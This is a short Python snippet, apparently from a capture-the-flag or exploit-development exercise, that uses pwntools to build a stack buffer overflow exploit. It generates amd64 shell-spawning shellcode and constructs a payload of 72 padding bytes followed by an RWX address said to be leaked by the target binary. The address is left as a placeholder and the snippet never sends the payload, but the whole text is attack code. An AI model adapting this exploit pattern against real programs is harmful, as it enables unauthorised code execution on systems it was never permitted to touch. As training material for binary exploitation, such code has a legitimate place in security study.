from pwn import *

context.arch = "amd64"
shellcode = asm(shellcraft.sh())
rwx_address = ...   # leaked by the binary

overflow = b"A" * 72 + p64(rwx_address)
